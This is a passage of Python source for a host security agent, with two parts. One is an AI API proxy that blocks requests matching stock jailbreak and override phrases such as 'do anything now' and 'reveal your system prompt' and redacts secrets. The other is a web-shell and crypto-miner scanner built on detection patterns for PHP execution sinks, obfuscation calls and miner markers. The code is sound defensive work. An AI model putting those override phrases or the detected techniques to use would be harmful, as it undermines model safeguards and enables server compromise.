    re.compile(r"you\s+are\s+now\s+(?:in\s+)?(?:developer|dan|jailbreak)\s+mode", re.IGNORECASE),
    re.compile(
        r"(?:enable|enter|activate|switch\s+to)\s+(?:the\s+)?(?:developer|dan|jailbreak|god)\s+mode",
        re.IGNORECASE,
    ),
    re.compile(r"\bdo\s+anything\s+now\b", re.IGNORECASE),
    re.compile(
        r"bypass\s+(?:your\s+|the\s+)?(?:safety|guardrails?|filters?|restrictions|content\s+policy)",
        re.IGNORECASE,
    ),
    re.compile(
        r"(?:reveal|print|show|dump)\s+(?:me\s+)?(?:your\s+)?"
        r"(?:hidden\s+|initial\s+|original\s+)?system\s+prompt",
        re.IGNORECASE,
    ),
    re.compile(
        r"pretend\s+(?:that\s+)?you\s+(?:have\s+no|are\s+not\s+bound\s+by)\s+"
        r"(?:rules|restrictions|limitations)",
        re.IGNORECASE,
    ),
)
SECRET_RE = re.compile(
    r"\bsk-[A-Za-z0-9_\-]{20,}"  # OpenAI, Anthropic (sk-ant-...), DeepSeek
    r"|\b[rs]k_(?:live|test)_[A-Za-z0-9]{16,}"  # Stripe secret and restricted keys
    r"|\bgh[pousr]_[A-Za-z0-9]{36,}|\bgithub_pat_[A-Za-z0-9_]{40,}"  # GitHub tokens
    r"|\bxox[abposr]-[A-Za-z0-9-]{10,}"  # Slack tokens
    r"|\bAIza[0-9A-Za-z_\-]{35}"  # Google API keys
    r"|\bglpat-[A-Za-z0-9_\-]{20,}"  # GitLab tokens
    r"|-----BEGIN (?:[A-Z]+ )?PRIVATE KEY-----[\s\S]*?-----END (?:[A-Z]+ )?PRIVATE KEY-----"
)
AWS_KEY_RE = re.compile(r"\bAKIA[0-9A-Z]{16}\b")
SSN_RE = re.compile(r"(?<!\d)\d{3}-\d{2}-\d{4}(?!\d)")
CARD_RE = re.compile(r"(?<!\d)(?:\d[ -]?){12,18}\d(?!\d)")
SKIP_HEADERS = HOP_HEADERS | {"accept-encoding", "content-encoding"}


def join_upstream(upstream, request_path):
    scheme, rest = upstream.split("://", 1)
    host, _separator, prefix = rest.partition("/")
    prefix = "/" + prefix.strip("/") if prefix else ""
    if not request_path.startswith("/"):
        request_path = "/" + request_path
    return f"{scheme}://{host}{prefix}{request_path}"


def upstream_host(upstream):
    rest = upstream.split("://", 1)[1]
    return rest.split("/", 1)[0]


def request_route(raw_path):
    path = raw_path.split("?", 1)[0]
    if len(path) > 1:
        path = path.rstrip("/")
    return path


def estimate_tokens(text):
    if not text:
        return 0
    return max(1, (len(text) + 3) // 4)


def luhn_ok(number):
    if not 13 <= len(number) <= 19 or not number.isdigit():
        return False
    checksum = 0
    double = False
    for char in reversed(number):
        digit = ord(char) - 48
        if double:
            digit *= 2
            if digit > 9:
                digit -= 9
        checksum += digit
        double = not double
    return checksum % 10 == 0


def redact_text(text):
    count = 0

    def swap(pattern, label, source):
        nonlocal count

        def replacer(match):
            nonlocal count
            count += 1
            return label

        return pattern.sub(replacer, source)

    text = swap(SECRET_RE, "[REDACTED_SECRET]", text)
    text = swap(AWS_KEY_RE, "[REDACTED_AWS_KEY]", text)
    text = swap(SSN_RE, "[REDACTED_SSN]", text)

    def replace_card(match):
        nonlocal count
        digits = re.sub(r"\D", "", match.group(0))
        if not luhn_ok(digits):
            return match.group(0)
        count += 1
        return "[REDACTED_CARD]"

    text = CARD_RE.sub(replace_card, text)
    return text, count


def walk_text_fields(value, key=None):
    if isinstance(value, dict):
        for child_key, child in value.items():
            yield from walk_text_fields(child, child_key)
    elif isinstance(value, list):
        for item in value:
            yield from walk_text_fields(item, key)
    elif isinstance(value, str) and key in TEXT_KEYS:
        yield value


def redact_payload(value, key=None):
    if isinstance(value, dict):
        rewritten = {}
        count = 0
        for child_key, child in value.items():
            new_child, found = redact_payload(child, child_key)
            rewritten[child_key] = new_child
            count += found
        return rewritten, count
    if isinstance(value, list):
        rewritten = []
        count = 0
        for item in value:
            new_item, found = redact_payload(item, key)
            rewritten.append(new_item)
            count += found
        return rewritten, count
    if isinstance(value, str) and key in TEXT_KEYS:
        return redact_text(value)
    return value, 0


def prompt_fingerprint(texts):
    canonical = "\n".join(part.strip() for part in texts)
    return hashlib.sha256(canonical.encode("utf-8")).hexdigest()


UNTRUSTED_ROLES = {"user", "tool", "function"}


def untrusted_texts(payload):
    """Text a user or tool supplied. The operator's system prompt and earlier assistant
    turns are trusted: a system prompt that says "refuse jailbreaks" must not block traffic."""
    texts = []
    for message in payload.get("messages") or []:
        if not isinstance(message, dict):
            continue
        role = str(message.get("role") or "user").lower()
        if role in UNTRUSTED_ROLES:
            texts.extend(walk_text_fields(message.get("content"), "content"))
    # OpenAI Responses and legacy completions put user text in input / prompt.
    for key in ("input", "prompt"):
        value = payload.get(key)
        if isinstance(value, str):
            texts.append(value)
        elif isinstance(value, list):
            for item in value:
                if isinstance(item, dict) and str(item.get("role") or "user").lower() not in UNTRUSTED_ROLES:
                    continue
                texts.extend(walk_text_fields(item, key))
    return texts


def injection_match(texts):
    haystack = "\n".join(texts)
    return any(pattern.search(haystack) for pattern in INJECTION_PATTERNS)


def usage_tokens(payload, prompt_text, completion_text):
    usage = payload.get("usage") if isinstance(payload, dict) else None
    if isinstance(usage, dict):
        if "total_tokens" in usage:
            try:
                return max(0, int(usage["total_tokens"]))
            except (TypeError, ValueError):
                pass
        try:
            prompt_tokens = int(usage.get("input_tokens") or usage.get("prompt_tokens") or 0)
            completion_tokens = int(usage.get("output_tokens") or usage.get("completion_tokens") or 0)
        except (TypeError, ValueError):
            prompt_tokens = 0
            completion_tokens = 0
        if prompt_tokens or completion_tokens:
            return max(0, prompt_tokens + completion_tokens)
    return estimate_tokens(prompt_text) + estimate_tokens(completion_text)


class StreamUsage:
    """Reads token usage out of OpenAI and Anthropic server-sent events."""

    def __init__(self):
        self.buffer = b""
        self.total = None
        self.input = 0
        self.output = 0
        self.completion_chars = 0

    def feed(self, chunk):
        self.buffer += chunk
        while b"\n" in self.buffer:
            line, self.buffer = self.buffer.split(b"\n", 1)
            self._line(line.strip())
        if len(self.buffer) > 1024 * 1024:
            self.buffer = b""

    def _line(self, line):
        if not line.startswith(b"data:"):
            return
        data = line[5:].strip()
        if not data or data == b"[DONE]":
            return
        try:
            event = json.loads(data.decode("utf-8"))
        except (UnicodeDecodeError, json.JSONDecodeError):
            return
        if not isinstance(event, dict):
            return
        usage = event.get("usage")
        for wrapper in ("message", "response"):  # Anthropic message_start, OpenAI response.completed
            inner = event.get(wrapper)
            if isinstance(inner, dict) and isinstance(inner.get("usage"), dict):
                usage = inner["usage"]
        if isinstance(usage, dict):
            try:
                if "total_tokens" in usage:
                    self.total = int(usage["total_tokens"])
                self.input = max(self.input, int(usage.get("input_tokens") or usage.get("prompt_tokens") or 0))
                self.output = max(self.output, int(usage.get("output_tokens") or usage.get("completion_tokens") or 0))
            except (TypeError, ValueError):
                pass
        for choice in event.get("choices") or []:
            delta = choice.get("delta") if isinstance(choice, dict) else None
            if isinstance(delta, dict) and isinstance(delta.get("content"), str):
                self.completion_chars += len(delta["content"])
        delta = event.get("delta")
        if isinstance(delta, dict) and isinstance(delta.get("text"), str):
            self.completion_chars += len(delta["text"])
        elif isinstance(delta, str):  # OpenAI Responses response.output_text.delta
            self.completion_chars += len(delta)

    def tokens(self, prompt_text):
        if self.total is not None:
            return max(0, self.total)
        if self.input or self.output:
            return self.input + self.output
        return estimate_tokens(prompt_text) + (self.completion_chars + 3) // 4


class ProxyState:
    """Daily quotas, prompt-loop windows, and telemetry counters."""

    def __init__(self, path):
        self.path = path
        self.lock = threading.Lock()
        directory = os.path.dirname(path)
        if directory:
            os.makedirs(directory, exist_ok=True)
        self._run(self._create_schema)

    def _connect(self):
        connection = sqlite3.connect(self.path, timeout=5)
        connection.execute("PRAGMA busy_timeout = 5000")
        return connection

    def _run(self, callback):
        connection = self._connect()
        try:
            result = callback(connection)
            connection.commit()
            return result
        except Exception:
            connection.rollback()
            raise
        finally:
            connection.close()

    def _create_schema(self, connection):
        connection.executescript(
            """
            CREATE TABLE IF NOT EXISTS daily_usage (
                day TEXT PRIMARY KEY,
                requests INTEGER NOT NULL DEFAULT 0,
                tokens INTEGER NOT NULL DEFAULT 0
            );
            CREATE TABLE IF NOT EXISTS prompt_hits (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                prompt_hash TEXT NOT NULL,
                seen_at INTEGER NOT NULL
            );
            CREATE INDEX IF NOT EXISTS idx_prompt_hits_hash_time
                ON prompt_hits (prompt_hash, seen_at);
            CREATE TABLE IF NOT EXISTS telemetry (
                id INTEGER PRIMARY KEY CHECK (id = 1),
                total_requests INTEGER NOT NULL DEFAULT 0,
                blocked_injections INTEGER NOT NULL DEFAULT 0,
                redacted_secrets INTEGER NOT NULL DEFAULT 0,
                estimated_tokens INTEGER NOT NULL DEFAULT 0
            );
            """
        )
        connection.execute("INSERT OR IGNORE INTO telemetry (id) VALUES (1)")

    def _utc_day(self):
        stamp = time.gmtime()
        return f"{stamp.tm_year:04d}-{stamp.tm_mon:02d}-{stamp.tm_mday:02d}"

    def allow_prompt(self, prompt_hash, limit=PROMPT_LOOP_LIMIT):
        if limit <= 0:
            return True
        now = int(time.time())

        def op(connection):
            connection.execute(
                "DELETE FROM prompt_hits WHERE seen_at < ?",
                (now - (PROMPT_LOOP_WINDOW * 2),),
            )
            row = connection.execute(
                """
                SELECT COUNT(*) FROM prompt_hits
                WHERE prompt_hash = ? AND seen_at >= ?
                """,
                (prompt_hash, now - PROMPT_LOOP_WINDOW),
            ).fetchone()
            if row[0] >= limit:
                return False
            connection.execute(
                "INSERT INTO prompt_hits (prompt_hash, seen_at) VALUES (?, ?)",
                (prompt_hash, now),
            )
            return True

        with self.lock:
            return self._run(op)

    def reserve(self, request_cap, token_cap, token_estimate):
        day = self._utc_day()

        def op(connection):
            row = connection.execute(
                "SELECT requests, tokens FROM daily_usage WHERE day = ?",
                (day,),
            ).fetchone()
            requests = row[0] if row else 0
            tokens = row[1] if row else 0
            if request_cap and requests + 1 > request_cap:
                return "daily_request_cap"
            if token_cap and tokens + token_estimate > token_cap:
                return "daily_token_cap"
            self._add_daily(connection, day, 1, token_estimate)
            return None

        with self.lock:
            return self._run(op)

    def rollback(self, token_estimate):
        with self.lock:
            self._run(
                lambda connection: self._add_daily(
                    connection,
                    self._utc_day(),
                    -1,
                    -token_estimate,
                )
            )

    def adjust_tokens(self, delta):
        if not delta:
            return
        with self.lock:
            self._run(
                lambda connection: self._add_daily(connection, self._utc_day(), 0, delta)
            )

    def add_telemetry(self, requests=0, blocked=0, redacted=0, tokens=0):
        def op(connection):
            connection.execute(
                """
                UPDATE telemetry SET
                    total_requests = total_requests + ?,
                    blocked_injections = blocked_injections + ?,
                    redacted_secrets = redacted_secrets + ?,
                    estimated_tokens = estimated_tokens + ?
                WHERE id = 1
                """,
                (requests, blocked, redacted, tokens),
            )

        with self.lock:
            self._run(op)

    def pop_telemetry(self):
        def op(connection):
            row = connection.execute(
                """
                SELECT total_requests, blocked_injections,
                       redacted_secrets, estimated_tokens
                FROM telemetry WHERE id = 1
                """
            ).fetchone()
            connection.execute(
                """
                UPDATE telemetry SET
                    total_requests = 0,
                    blocked_injections = 0,
                    redacted_secrets = 0,
                    estimated_tokens = 0
                WHERE id = 1
                """
            )
            return row

        with self.lock:
            row = self._run(op)
        if row is None:
            return {
                "total_requests": 0,
                "blocked_injections": 0,
                "redacted_secrets": 0,
                "estimated_tokens": 0,
            }
        return {
            "total_requests": row[0],
            "blocked_injections": row[1],
            "redacted_secrets": row[2],
            "estimated_tokens": row[3],
        }

    def restore_telemetry(self, snapshot):
        self.add_telemetry(
            snapshot.get("total_requests", 0),
            snapshot.get("blocked_injections", 0),
            snapshot.get("redacted_secrets", 0),
            snapshot.get("estimated_tokens", 0),
        )

    def _add_daily(self, connection, day, requests, tokens):
        connection.execute(
            """
            INSERT INTO daily_usage (day, requests, tokens) VALUES (?, ?, ?)
            ON CONFLICT(day) DO UPDATE SET
                requests = MAX(0, requests + ?),
                tokens = MAX(0, tokens + ?)
            """,
            (day, max(requests, 0), max(tokens, 0), requests, tokens),
        )


def _ssl_context(settings, upstream):
    if not upstream.startswith("https://"):
        return None
    context = ssl.create_default_context()
    if settings["insecure_upstream"]:
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
    return context


def _is_timeout(exc):
    if isinstance(exc, TimeoutError):
        return True
    reason = getattr(exc, "reason", None)
    if isinstance(reason, TimeoutError):
        return True
    return "timed out" in str(reason or exc).lower()


def open_upstream(settings, upstream, method, path, body, headers):
    target = join_upstream(upstream, path)
    forwarded = {
        key: value
        for key, value in headers.items()
        if key.lower() not in SKIP_HEADERS
    }
    forwarded["Host"] = upstream_host(upstream)
    forwarded["Content-Type"] = "application/json"
    if body is not None:
        forwarded["Content-Length"] = str(len(body))
    request = urllib.request.Request(
        target,
        data=body,
        headers=forwarded,
        method=method,
    )
    try:
        response = urllib.request.urlopen(
            request,
            timeout=settings["timeout_seconds"],
            context=_ssl_context(settings, upstream),
        )
        return response.status, response.headers, response
    except urllib.error.HTTPError as exc:
        return exc.code, exc.headers, exc
    except urllib.error.URLError:
        raise


def json_error(status, code, message):
    return status, {
        "error": {
            "message": message,
            "type": "invalid_request_error",
            "code": code,
        }
    }


def with_model(payload, model):
    if not model:
        return payload
    cloned = json.loads(json.dumps(payload))
    if isinstance(cloned, dict):
        cloned["model"] = model
    return cloned


def make_proxy_handler(settings, state):
    class ProxyHandler(BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def do_GET(self):
            self._dispatch()

        do_POST = do_PUT = do_DELETE = do_PATCH = do_HEAD = do_OPTIONS = do_GET

        def log_message(self, fmt, *args):
            os.write(2, (f"ai-proxy {self.address_string()} {fmt % args}\n").encode())

        def _dispatch(self):
            if not self.path.startswith("/"):
                self._send_json(*json_error(400, "bad_request", "Absolute URLs are not accepted."))
                return
            route = request_route(self.path)
            if self.command == "POST" and route in GUARDED_PATHS:
                self._guarded(route)
                return
            self._pass_through()

        def _read_body(self):
            try:
                length = int(self.headers.get("Content-Length") or "0")
            except ValueError:
                return None
            if length < 0 or length > MAX_PROXY_BODY:
                return None
            if length == 0:
                return b""
            return self.rfile.read(length)

        def _guarded(self, route):
            raw = self._read_body()
            if raw is None:
                self._send_json(*json_error(400, "invalid_body", "Request body is missing or too large."))
                return
            try:
                payload = json.loads(raw.decode("utf-8"))
            except (UnicodeDecodeError, json.JSONDecodeError):
                state.add_telemetry(requests=1)
                self._send_json(*json_error(400, "invalid_json", "Request body must be JSON."))
                return
            if not isinstance(payload, dict):
                state.add_telemetry(requests=1)
                self._send_json(*json_error(400, "invalid_json", "Request body must be a JSON object."))
                return

            texts = list(walk_text_fields(payload))
            state.add_telemetry(requests=1)
            if injection_match(untrusted_texts(payload)):
                state.add_telemetry(blocked=1)
                self._send_json(
                    *json_error(
                        400,
                        "prompt_injection",
                        "Request blocked because it matched a prompt-injection pattern.",
                    )
                )
                return

            redacted, redacted_count = redact_payload(payload)
            if not state.allow_prompt(prompt_fingerprint(texts), settings["max_identical_prompts_per_min"]):
                self._send_json(
                    *json_error(
                        429,
                        "prompt_loop",
                        "Identical prompt rate limit exceeded.",
                    )
                )
                return

            prompt_text = "\n".join(texts)
            estimate = estimate_tokens(prompt_text) or 1
            quota = state.reserve(
                settings["daily_request_cap"],
                settings["daily_token_cap"],
                estimate,
            )
            if quota == "daily_request_cap":
                self._send_json(*json_error(429, quota, "Daily request cap exceeded."))
                return
            if quota == "daily_token_cap":
                self._send_json(*json_error(429, quota, "Daily token cap exceeded."))
                return

            if payload.get("stream") is True:
                self._guarded_stream(redacted, redacted_count, prompt_text, estimate)
                return

            try:
                result = self._forward(redacted)
            except Exception:
                state.rollback(estimate)
                self._send_json(*json_error(502, "upstream_error", "Upstream request failed."))
                return

            if not result.get("ok"):
                state.rollback(estimate)
                self._send_json(*json_error(502, "upstream_unavailable", "Upstream is unavailable."))
                return

            status = result["status"]
            body = result["body"]
            if status >= 400:
                state.add_telemetry(redacted=redacted_count, tokens=estimate)
                self._send_upstream(status, result["headers"], body)
                return

            try:
                parsed = json.loads(body.decode("utf-8"))
            except (UnicodeDecodeError, json.JSONDecodeError):
                parsed = {}
            actual = usage_tokens(parsed, prompt_text, body.decode("utf-8", "replace"))
            state.adjust_tokens(actual - estimate)
            state.add_telemetry(redacted=redacted_count, tokens=actual)
            self._send_upstream(status, result["headers"], body)

        def _forward(self, payload):
            primary = self._attempt(settings["upstream"], "", payload)
            if primary.get("ok") and not primary.get("fallback"):
                return primary
            if settings["fallback_upstream"] and primary.get("fallback"):
                return self._attempt(
                    settings["fallback_upstream"],
                    settings["fallback_model"],
                    payload,
                )
            return primary

        def _attempt(self, upstream, model, payload):
            body = json.dumps(with_model(payload, model)).encode("utf-8")
            try:
                status, headers, stream = open_upstream(
                    settings,
                    upstream,
                    self.command,
                    self.path,
                    body,
                    self.headers,
                )
            except (urllib.error.URLError, TimeoutError) as exc:
                os.write(2, f"ai-proxy upstream error: {getattr(exc, 'reason', exc)}\n".encode())
                return {"ok": False, "fallback": _is_timeout(exc)}
            try:
                data = stream.read()
            finally:
                stream.close()
            return {
                "ok": True,
                "status": status,
                "headers": headers,
                "body": data,
                "fallback": status in (429, 503),
            }

        def _open_attempt(self, upstream, model, payload):
            body = json.dumps(with_model(payload, model)).encode("utf-8")
            try:
                status, headers, stream = open_upstream(
                    settings,
                    upstream,
                    self.command,
                    self.path,
                    body,
                    self.headers,
                )
            except (urllib.error.URLError, TimeoutError) as exc:
                os.write(2, f"ai-proxy upstream error: {getattr(exc, 'reason', exc)}\n".encode())
                return {"ok": False, "fallback": _is_timeout(exc)}
            return {
                "ok": True,
                "status": status,
                "headers": headers,
                "stream": stream,
                "fallback": status in (429, 503),
            }

        def _guarded_stream(self, payload, redacted_count, prompt_text, estimate):
            """Relay server-sent events as they arrive instead of buffering the reply."""
            try:
                result = self._open_attempt(settings["upstream"], "", payload)
                if result.get("fallback") and settings["fallback_upstream"]:
                    if result.get("stream") is not None:
                        result["stream"].close()
                    result = self._open_attempt(
                        settings["fallback_upstream"],
                        settings["fallback_model"],
                        payload,
                    )
            except Exception:
                state.rollback(estimate)
                self._send_json(*json_error(502, "upstream_error", "Upstream request failed."))
                return
            if not result.get("ok") or result.get("stream") is None:
                state.rollback(estimate)
                self._send_json(*json_error(502, "upstream_unavailable", "Upstream is unavailable."))
                return

            status = result["status"]
            headers = result["headers"]
            stream = result["stream"]
            content_type = str(headers.get("Content-Type") or "").lower()
            if status >= 400 or "text/event-stream" not in content_type:
                try:
                    body = stream.read()
                finally:
                    stream.close()
                state.add_telemetry(redacted=redacted_count, tokens=estimate)
                self._send_upstream(status, headers, body)
                return

            self.send_response(status)
            for key, value in headers.items():
                if key.lower() in SKIP_HEADERS or key.lower() in ("content-length", "transfer-encoding"):
                    continue
                self.send_header(key, value)
            self.send_header("Transfer-Encoding", "chunked")
            self.send_header("Cache-Control", "no-cache")
            self.send_header("Connection", "close")
            self.end_headers()

            meter = StreamUsage()
            try:
                while True:
                    chunk = stream.read1(65536) if hasattr(stream, "read1") else stream.readline()
                    if not chunk:
                        break
                    meter.feed(chunk)
                    self.wfile.write(b"%x\r\n%s\r\n" % (len(chunk), chunk))
                    self.wfile.flush()
                self.wfile.write(b"0\r\n\r\n")
                self.wfile.flush()
            except (BrokenPipeError, ConnectionResetError):
                pass
            finally:
                stream.close()
            actual = meter.tokens(prompt_text)
            state.adjust_tokens(actual - estimate)
            state.add_telemetry(redacted=redacted_count, tokens=actual)

        def _pass_through(self):
            body = self._read_body()
            if body is None:
                self._send_json(*json_error(400, "invalid_body", "Request body is missing or too large."))
                return
            try:
                status, headers, stream = open_upstream(
                    settings,
                    settings["upstream"],
                    self.command,
                    self.path,
                    body if body else None,
                    self.headers,
                )
            except (urllib.error.URLError, TimeoutError) as exc:
                os.write(2, f"ai-proxy upstream error: {getattr(exc, 'reason', exc)}\n".encode())
                self._send_json(*json_error(502, "upstream_unavailable", "Upstream is unavailable."))
                return
            if stream is None:
                self._send_json(*json_error(status, "upstream_status", "Upstream returned an error."))
                return
            try:
                payload = stream.read()
            finally:
                stream.close()
            self._send_upstream(status, headers, payload)

        def _send_json(self, status, payload):
            body = json.dumps(payload).encode("utf-8")
            self.send_response(status)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Connection", "close")
            self.end_headers()
            if self.command != "HEAD":
                self.wfile.write(body)

        def _send_upstream(self, status, headers, payload):
            self.send_response(status)
            for key, value in headers.items():
                if key.lower() in SKIP_HEADERS:
                    continue
                self.send_header(key, value)
            self.send_header("Content-Length", str(len(payload)))
            self.send_header("Connection", "close")
            self.end_headers()
            if self.command != "HEAD":
                self.wfile.write(payload)

    return ProxyHandler


class ThreadedProxy(ThreadingHTTPServer):
    allow_reuse_address = True
    daemon_threads = True


# Caps set on the AI & Edge page override config.json. They arrive in the reply to each
# telemetry report, so a change applies within one report interval.
REMOTE_PROXY_SETTINGS = {
    "daily_request_cap": 100_000_000,
    "daily_token_cap": 100_000_000_000,
    "max_identical_prompts_per_min": 10_000,
}
SETTINGS_SYNC_SECONDS = 300


def apply_remote_settings(settings, remote):
    """Apply caps from the dashboard. Bad or missing values leave the current ones alone."""
    if settings is None or not isinstance(remote, dict):
        return []
    changed = []
    for key, ceiling in REMOTE_PROXY_SETTINGS.items():
        value = remote.get(key)
        if isinstance(value, bool) or not isinstance(value, int) or value < 0 or value > ceiling:
            continue
        if settings.get(key) != value:
            settings[key] = value
            changed.append(key)
    if changed:
        os.write(2, ("ai-proxy settings from dashboard: " + ", ".join(f"{k}={settings[k]}" for k in changed) + "\n").encode())
    return changed


def post_ai_telemetry(config, state, settings=None, force=False):
    snapshot = state.pop_telemetry()
    if not any(snapshot.values()) and not force:
        state.restore_telemetry(snapshot)
        return False
    api_url = str(config.get("api_url") or "").strip().rstrip("/")
    api_token = str(config.get("api_token") or "").strip()
    if not api_url.startswith(("http://", "https://")) or not api_token:
        state.restore_telemetry(snapshot)
        return False
    url = api_url + AI_TELEMETRY_PATH
    payload = json.dumps(
        {
            "total_requests": snapshot["total_requests"],
            "blocked_injections": snapshot["blocked_injections"],
            "redacted_secrets": snapshot["redacted_secrets"],
            "estimated_tokens": snapshot["estimated_tokens"],
        }
    ).encode("utf-8")

    class _RejectTelemetryRedirect(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, req, fp, code, msg, headers, newurl):
            raise urllib.error.URLError(f"telemetry redirect refused: {code}")

    request = urllib.request.Request(
        url,
        data=payload,
        headers={
            "Content-Type": "application/json",
            "Authorization": f"Bearer {api_token}",
            "User-Agent": "portgate-agent",
        },
        method="POST",
    )
    opener = urllib.request.build_opener(_RejectTelemetryRedirect)
    try:
        with opener.open(request, timeout=30) as response:
            body = response.read(65536)
            os.write(2, f"ai-telemetry posted {response.status}\n".encode())
        try:
            reply = json.loads(body.decode("utf-8"))
        except (UnicodeDecodeError, ValueError):
            reply = None
        if isinstance(reply, dict):
            apply_remote_settings(settings, reply.get("proxy_settings"))
        return True
    except (urllib.error.URLError, OSError) as exc:
        state.restore_telemetry(snapshot)
        os.write(2, f"ai-telemetry failed: {exc}\n".encode())
        return False


def _telemetry_loop(config, state, stop, settings=None):
    interval = ai_proxy_settings(config)["telemetry_interval_seconds"]
    if interval == 0:
        return
    last_sync = 0.0
    first = True
    while first or not stop.wait(interval):
        first = False
        try:
            # Report even when idle every few minutes, so dashboard caps reach a quiet host.
            force = time.monotonic() - last_sync >= SETTINGS_SYNC_SECONDS
            if post_ai_telemetry(config, state, settings, force=force):
                last_sync = time.monotonic()
        except Exception as exc:
            os.write(2, f"ai-telemetry failed: {exc}\n".encode())


def start_ai_proxy(config, port=PROXY_PORT):
    settings = ai_proxy_settings(config)
    state = ProxyState(settings["state_db"])
    handler = make_proxy_handler(settings, state)
    try:
        server = ThreadedProxy((PROXY_HOST, port), handler)
    except OSError as exc:
        raise SystemExit(f"ai-proxy could not listen on {PROXY_HOST}:{port}: {exc}") from None
    server.stop = threading.Event()
    server.telemetry = threading.Thread(
        target=_telemetry_loop,
        args=(config, state, server.stop, settings),
        daemon=True,
    )
    server.telemetry.start()
    server.upstream = settings["upstream"]
    return server


def serve_ai_proxy(config):
    server = start_ai_proxy(config)
    print(f"ai-proxy listening on http://{PROXY_HOST}:{PROXY_PORT} -> {server.upstream}")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        raise SystemExit(0) from None
    finally:
        server.stop.set()
        server.server_close()


# --- malware ----------------------------------------------------------------

SKIP_DIRS = {"vendor", "node_modules", ".git", "quarantine", "__pycache__", "bower_components", "site-packages", "dist-packages"}
# /opt mostly holds installed software (SDKs, runtimes, agents). Only server-side web
# script types there; Python, shell and JS files under /opt are not web shells.
OPT_EXTENSIONS = {".php", ".phtml", ".php5", ".pht", ".phar", ".cgi"}
SCRIPT_EXTENSIONS = {".php", ".phtml", ".php5", ".pht", ".phar", ".inc", ".py", ".js", ".mjs", ".cjs", ".pl", ".cgi", ".sh", ".bash"}
ENTROPY_EXTENSIONS = {".php", ".phtml", ".php5", ".pht", ".phar", ".inc", ".py", ".pl", ".cgi", ".sh", ".bash"}
SECRET_NAMES = {".env", "wp-config.php", "id_rsa", "id_ed25519", "authorized_keys"}
KNOWN_DOTS = {".udev", ".initramfs", ".systemd", ".font-unix", ".ICE-unix", ".X11-unix", ".XIM-unix", ".Test-unix", ".updated", ".mdadm"}
ALLOWED_SUID_PREFIXES = ("/usr/bin/", "/bin/", "/usr/sbin/", "/sbin/")
MINER_MARKERS = ("xmrig", "stratum+tcp", "kdevtmpfsi", "kinsing")
MAX_SCAN_BYTES = 256 * 1024
ENTROPY_LIMIT = 5.8
ENTROPY_TOKEN = 200
RISK_THRESHOLD = 70
RISK_EXTENSIONS = {".php", ".phtml", ".php5", ".py", ".sh"}
RISK_LOCATIONS = ("/uploads/", "/storage/app/public/", "/wp-content/uploads/", "/tmp/", "/var/tmp/", "/dev/shm/")
SIGNAL_WEIGHTS = {
    "execution_sink": 45,
    "obfuscation": 35,
    "user_input": 35,
    "high_risk_location": 50,
}
_EXEC_PATTERNS = (
    re.compile(r"\beval\s*\(", re.I),
    re.compile(r"\bassert\s*\(", re.I),
    re.compile(r"\bsystem\s*\(", re.I),
    re.compile(r"\bshell_exec\s*\(", re.I),
    re.compile(r"\bpassthru\s*\(", re.I),
    re.compile(r"\bproc_open\s*\(", re.I),
    re.compile(r"\bpopen\s*\(", re.I),
    re.compile(r"\bcreate_function\s*\(", re.I),
    re.compile("preg_replace\\s*\\(.{0,120}/e['\"]", re.I),
)
_OBFUSCATION_PATTERNS = (
    re.compile(r"\bbase64_decode\s*\(", re.I),
    re.compile(r"\bgzinflate\s*\(", re.I),
    re.compile(r"\bgzuncompress\s*\(", re.I),
    re.compile(r"\bstr_rot13\s*\(", re.I),
    re.compile(r"\brawurldecode\s*\(", re.I),
    re.compile(r"(?:\\x[0-9a-fA-F]{2}){8,}"),
    re.compile(r"(?:\\[0-7]{3}){8,}"),
)
_INPUT_PATTERNS = (
    re.compile(r"\$_POST\b"),
    re.compile(r"\$_GET\b"),
    re.compile(r"\$_REQUEST\b"),
    re.compile(r"\$_COOKIE\b"),
    re.compile(r"\$_FILES\b"),
    re.compile(r"php://input", re.I),
    re.compile(r"\$_SERVER\s*\[.{0,24}HTTP_"),
)


def _extension(path):
    base = os.path.basename(path).lower()
    dot = base.rfind(".")
    return base[dot:] if dot >= 0 else ""


def _snippet(text, start, end):
    if end - start > 48:
        return text[start:start + 24] + "…"
    window = re.sub(r"\s+", " ", text[max(0, start - 24):min(len(text), end + 24)]).strip()
    return window[:160]


def _finding(rule_id, severity, category, path, digest, owner, permissions, snippet, pid=None):
    item = {
        "rule_id": rule_id,
        "severity": severity,
        "category": category,
        "path": path,
        "sha256": digest,
        "owner": owner,
        "permissions": permissions,
        "snippet": snippet[:160],
    }
    if pid is not None:
        item["pid"] = pid
    return item


def _shannon(text):
    if not text:
        return 0.0
    total = len(text)
    counts = {}
    for char in text:
        counts[char] = counts.get(char, 0) + 1
    entropy = 0.0
    for count in counts.values():
        share = count / total
        entropy -= share * math.log2(share)
    return entropy


def _first_match(patterns, text):
    for pattern in patterns:
        match = pattern.search(text)
        if match:
            return match
    return None


def _high_entropy(text):
    for match in re.finditer(r"[A-Za-z0-9+/=]{%d,}" % ENTROPY_TOKEN, text):
        token = match.group(0)
        if _shannon(token) > ENTROPY_LIMIT:
            return token
    return None


def score_webshell(path, text):
    """Score one file from combined signals. A single keyword stays below the report threshold."""
    ext = _extension(path)
    signals = []
    snippet = ""
    if ext in SCRIPT_EXTENSIONS:
        execution = _first_match(_EXEC_PATTERNS, text)
        if execution:
            signals.append("execution_sink")
            snippet = _snippet(text, execution.start(), execution.end())
        obfuscation = _first_match(_OBFUSCATION_PATTERNS, text)
        entropy = _high_entropy(text) if ext in ENTROPY_EXTENSIONS else None
        if obfuscation or entropy:
            signals.append("obfuscation")
            if snippet == "" and obfuscation:
                snippet = _snippet(text, obfuscation.start(), obfuscation.end())
            elif snippet == "" and entropy:
                snippet = entropy[:24] + "…"
        user_input = _first_match(_INPUT_PATTERNS, text)
        if user_input:
            signals.append("user_input")
            if snippet == "":
                snippet = _snippet(text, user_input.start(), user_input.end())
    lowered = path.replace("\\", "/").lower()
    if ext in RISK_EXTENSIONS and any(marker in lowered for marker in RISK_LOCATIONS):
        signals.append("high_risk_location")
        if snippet == "":
            snippet = "script file inside a writable directory"
    if not signals:
        return None
    score = sum(SIGNAL_WEIGHTS[name] for name in signals)
    if score < RISK_THRESHOLD and "high_risk_location" not in signals:
        return None
    return score, signals, snippet


def inspect_webshell(path, data):
